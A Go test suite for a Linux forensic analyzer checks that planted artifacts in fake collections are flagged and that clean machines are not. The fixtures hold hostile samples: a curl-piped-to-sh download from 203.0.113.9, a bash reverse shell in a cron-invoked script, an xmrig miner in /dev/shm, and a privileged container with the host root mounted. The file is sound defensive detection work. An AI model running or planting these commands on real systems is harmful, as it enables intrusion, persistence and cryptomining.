package analysis

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const inspecaoDocker = `[
 {"Id":"aaaaaaaaaaaaaaaaaaaaaaaa","Name":"/pentefino-lab","Created":"2027-01-10T12:01:00.5Z","Path":"/pentefino-lab","Args":[],
  "State":{"Status":"created","StartedAt":"0001-01-01T00:00:00Z"},"Config":{"Image":"pentefino-lab:vazia"},
  "HostConfig":{"Privileged":true,"NetworkMode":"default","Binds":["/:/hospedeiro"]},"Mounts":[]},
 {"Id":"bbbbbbbbbbbbbbbbbbbbbbbb","Name":"/agente","Created":"2027-01-09T08:00:00Z","Path":"/bin/agente","Args":["--porta","9100"],
  "State":{"Status":"running","StartedAt":"2027-01-09T08:00:01Z"},"Config":{"Image":"exemplo/agente:1"},
  "HostConfig":{"Privileged":true,"NetworkMode":"host","PidMode":"host"},"Mounts":[{"Type":"bind","Source":"/proc","Destination":"/host/proc"}]},
 {"Id":"cccccccccccccccccccccccc","Name":"/painel","Created":"2027-01-09T09:00:00Z","Path":"/painel","Args":null,
  "State":{"Status":"running","StartedAt":"2027-01-09T09:00:01Z"},"Config":{"Image":"exemplo/painel:2"},
  "HostConfig":{"Privileged":false,"NetworkMode":"bridge"},"Mounts":[{"Type":"bind","Source":"/var/run/docker.sock","Destination":"/var/run/docker.sock"},{"Type":"volume","Source":"/var/lib/docker/volumes/x/_data","Destination":"/dados"}]},
 {"Id":"dddddddddddddddddddddddd","Name":"/web","Created":"2027-01-09T10:00:00Z","Path":"nginx","Args":["-g","daemon off;"],
  "State":{"Status":"running","StartedAt":"2027-01-09T10:00:01Z"},"Config":{"Image":"nginx:1.27"},
  "HostConfig":{"Privileged":false,"NetworkMode":"bridge"},"Mounts":[{"Type":"bind","Source":"/srv/site","Destination":"/usr/share/nginx/html"}]}
]`

func TestSessoesAuditdEDocker(t *testing.T) {
	ad := filepath.Join("..", "artefatos")
	col := coletaFalsa(t, "lnx", map[string]string{
		"arquivos/var/log/wtmp":            lerTeste(t, filepath.Join(ad, "utmp", "testdata", "wtmp")),
		"arquivos/var/log/btmp":            lerTeste(t, filepath.Join(ad, "utmp", "testdata", "btmp")),
		"arquivos/var/log/audit/audit.log": lerTeste(t, filepath.Join(ad, "auditd", "testdata", "exemplo.log")),
		"docker/inspecao.json":             inspecaoDocker,
		"arquivos/bodyfile.txt":            "0|/etc/passwd|1|r/rrw-r--r--|0|0|10|1|1|1|1\n",
	})
	r, err := Analisar(col, Opcoes{}, "teste")
	if err != nil {
		t.Fatal(err)
	}
	l := r.Linux
	if l == nil || l.Logins != 2 || l.LoginsFalhos != 2 || len(l.Execucoes) != 3 || l.EventosAudit != 7 || len(l.Conteineres) != 4 || !l.TemBodyfile {
		t.Fatalf("resumo inesperado: %+v (avisos %v)", l, r.Avisos)
	}
	x := l.Execucoes[0]
	if x.Comando != "bash -c curl http://203.0.113.9/x.sh | sh" || x.AUID != "1000" || x.UID != "0" || x.Pasta != "/home/ana" || x.Programa != "/usr/bin/bash" || x.ChaveRegr != "pentefino-lab" {
		t.Errorf("execução auditada: %+v", x)
	}
	regras := map[string]string{}
	for _, a := range r.Achados {
		if strings.HasPrefix(a.Regra, "lnx.auditd.") || strings.HasPrefix(a.Regra, "lnx.conteiner.") {
			regras[a.Regra+" "+a.Titulo] = a.Severidade.String()
		}
	}
	esperado := map[string]string{
		"lnx.auditd.comando Comando suspeito registrado pelo auditd: bash -c curl http://203.0.113.9/x.sh | sh": "alta",
		"lnx.conteiner.raiz_montada Contêiner com a raiz da máquina montada: pentefino-lab":                     "alta",
		"lnx.conteiner.privilegiado Contêiner em modo privilegiado: agente":                                     "média",
		"lnx.conteiner.soquete Contêiner com acesso ao soquete do runtime (docker.sock): painel":                "baixa",
	}
	if len(regras) != len(esperado) {
		t.Errorf("achados: %v", regras)
	}
	for k, v := range esperado {
		if regras[k] != v {
			t.Errorf("achado %q: severidade %q; esperado %q", k, regras[k], v)
		}
	}
	var linha []string
	for _, e := range r.Eventos {
		switch e.Fonte {
		case "wtmp", "btmp", "auditd", "docker":
			linha = append(linha, e.Horario.Format("15:04:05")+" "+e.Fonte+" "+e.Tipo)
		}
	}
	for _, quer := range []string{"11:00:00 wtmp inicialização do sistema", "12:00:00 wtmp login", "12:05:00 wtmp login", "12:10:00 btmp login com falha",
		"12:00:00 auditd comando suspeito", "12:00:10 auditd autenticação ou conta", "12:00:21 auditd autenticação ou conta", "12:01:00 docker contêiner criado"} {
		if !strings.Contains("\n"+strings.Join(linha, "\n")+"\n", "\n"+quer+"\n") {
			t.Errorf("linha do tempo sem %q:\n%s", quer, strings.Join(linha, "\n"))
		}
	}
	saida := t.TempDir()
	if _, err := r.Gravar(saida, col); err != nil {
		t.Fatal(err)
	}
	for nome, trecho := range map[string]string{"sessoes.csv": "login com falha,admin,ssh:notty,198.51.100.9,198.51.100.9", "auditd_execucoes.csv": "ls -la /home/ana/x",
		"relatorio.html": "Sessões, auditoria e contêineres"} {
		b, err := os.ReadFile(filepath.Join(saida, nome))
		if err != nil || !strings.Contains(string(b), trecho) {
			t.Errorf("%s sem %q (erro %v)", nome, trecho, err)
		}
	}
}

// Máquina limpa: logins normais, contêiner comum e auditoria sem comandos
// suspeitos não geram achado.
func TestLinuxLimpoSemAchados(t *testing.T) {
	col := coletaFalsa(t, "limpo", map[string]string{
		"arquivos/var/log/wtmp": lerTeste(t, filepath.Join("..", "artefatos", "utmp", "testdata", "wtmp")),
		"arquivos/var/log/audit/audit.log": `type=SYSCALL msg=audit(1799582430.007:105): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=2 auid=1000 uid=1000 tty=pts1 comm="ls" exe="/usr/bin/ls" key=(null)
type=EXECVE msg=audit(1799582430.007:105): argc=2 a0="ls" a1="-la"
`,
		"docker/inspecao.json": `[{"Id":"dd","Name":"/web","Created":"2027-01-09T10:00:00Z","Path":"nginx","Args":[],"State":{"Status":"running"},"Config":{"Image":"nginx:1.27"},"HostConfig":{"Privileged":false},"Mounts":[]}]`,
	})
	r, err := Analisar(col, Opcoes{}, "teste")
	if err != nil {
		t.Fatal(err)
	}
	for _, a := range r.Achados {
		if a.Severidade >= Baixa {
			t.Errorf("achado inesperado em máquina limpa: %s (%s)", a.Titulo, a.Regra)
		}
	}
	if r.Linux == nil || len(r.Linux.Execucoes) != 1 || r.Linux.Execucoes[0].ChaveRegr != "" {
		t.Errorf("artefatos: %+v", r.Linux)
	}
}

// O cron que chama um script de nome inocente: a linha não diz nada, o
// conteúdo do script sim. E o cron que executa arquivo de pasta temporária.
func TestRegrasCronAlvos(t *testing.T) {
	alvo := func(caminho, conteudo string) string {
		b, _ := json.Marshal(map[string]any{"caminho": caminho, "citado_em": []string{"/etc/cron.d/lab"}, "estado": "arquivo",
			"mtime_utc": "2027-01-02T10:00:00Z", "sha256": strings.Repeat("a", 64), "texto": true, "conteudo": conteudo})
		return string(b) + "\n"
	}
	dir := coletaFalsa(t, "cron", map[string]string{
		"arquivos/etc/cron.d/lab": "*/5 * * * * root /usr/local/bin/atualiza.sh\n" +
			"0 3 * * * root bash /dev/shm/.k/roda.sh >/dev/null 2>&1\n",
		"persistencia/cron_alvos.jsonl": alvo("/usr/local/bin/atualiza.sh", "#!/bin/sh\n# bash -i >& /dev/tcp/1.2.3.4/1 (comentário não conta)\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n") +
			alvo("/dev/shm/.k/roda.sh", "#!/bin/sh\n./xmrig -o stratum+tcp://pool.example:3333\n"),
	})
	r, err := Analisar(dir, Opcoes{}, "teste")
	if err != nil {
		t.Fatal(err)
	}
	porRegra := map[string][]Achado{}
	for _, a := range r.Achados {
		porRegra[a.Regra] = append(porRegra[a.Regra], a)
	}
	if as := porRegra["lnx.persistencia.cron_caminho"]; len(as) != 1 || !strings.Contains(as[0].Explicacao, "/dev/shm/.k/roda.sh") {
		t.Errorf("cron_caminho: %+v", as)
	}
	as := porRegra["lnx.persistencia.cron_script"]
	if len(as) != 2 {
		t.Fatalf("cron_script: esperava 2, veio %d: %+v", len(as), as)
	}
	for _, a := range as {
		if strings.HasSuffix(a.Titulo, "atualiza.sh") && (a.Severidade != Critica || len(a.Evidencias) != 1) {
			t.Errorf("atualiza.sh: %v, %d evidência(s)", a.Severidade, len(a.Evidencias))
		}
	}
	if len(porRegra["lnx.persistencia.cron"]) != 0 {
		t.Errorf("a regra antiga não deveria disparar: as linhas do cron são inocentes")
	}
}

// Máquina limpa: agendamentos comuns de uma instalação Debian, administração
// rotineira e scripts que usam /tmp só como destino.
func TestRegrasCronAlvosMaquinaLimpa(t *testing.T) {
	alvo := func(caminho, conteudo string) string {
		b, _ := json.Marshal(map[string]any{"caminho": caminho, "citado_em": []string{"/etc/cron.d/x"}, "estado": "arquivo", "texto": true, "conteudo": conteudo})
		return string(b) + "\n"
	}
	dir := coletaFalsa(t, "limpa", map[string]string{
		"arquivos/etc/crontab": "SHELL=/bin/sh\nPATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin\n" +
			"17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n" +
			"25 6\t* * *\troot\ttest -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }\n",
		"arquivos/etc/cron.d/e2scrub_all": "30 3 * * 0 root test -e /run/systemd/system || SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron\n",
		"arquivos/etc/cron.d/php":         "09,39 *     * * *     root   [ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi\n",
		"arquivos/etc/cron.d/equipe": "0 2 * * * root /usr/local/bin/copia.sh > /tmp/copia.log 2>&1\n" +
			"0 4 * * * root find /tmp -type f -mtime +7 -delete\n" +
			"*/10 * * * * root flock -n /tmp/sinc.lock /opt/app/sinc.sh\n" +
			"0 5 * * * www-data tar czf /var/tmp/site.tgz /var/www\n",
		"arquivos/etc/anacrontab":            "1\t5\tcron.daily\trun-parts --report /etc/cron.daily\n",
		"arquivos/var/spool/cron/crontabs/u": "*/15 * * * * ~/bin/sincroniza.sh >> /tmp/sinc.log\n",
		"persistencia/cron_alvos.jsonl": alvo("/usr/local/bin/copia.sh", "#!/bin/sh\nset -e\ntmp=$(mktemp -d /tmp/copia.XXXX)\npg_dump banco | gzip > \"$tmp/banco.sql.gz\"\necho \"$SENHA\" | base64 -d > \"$tmp/chave\"\nchmod 600 /tmp/copia.log\nrsync -a \"$tmp/\" copia@10.0.0.5:/copias/\nrm -rf \"$tmp\"\n") +
			alvo("/usr/lib/php/sessionclean", "#!/bin/sh -e\n# limpa sessões antigas\nfind /var/lib/php/sessions -type f -cmin +24 -delete\necho dados | base64 -d\nuseradd -r php-fpm\n") +
			alvo("/opt/app/sinc.sh", "#!/bin/bash\ncurl -fsS https://api.example.com/v1/itens -o /var/lib/app/itens.json\n"),
	})
	r, err := Analisar(dir, Opcoes{}, "teste")
	if err != nil {
		t.Fatal(err)
	}
	for _, a := range r.Achados {
		if strings.HasPrefix(a.Regra, "lnx.persistencia.cron") {
			t.Errorf("achado inesperado em máquina limpa: %s (%s) %v", a.Titulo, a.Regra, a.Evidencias)
		}
	}
}
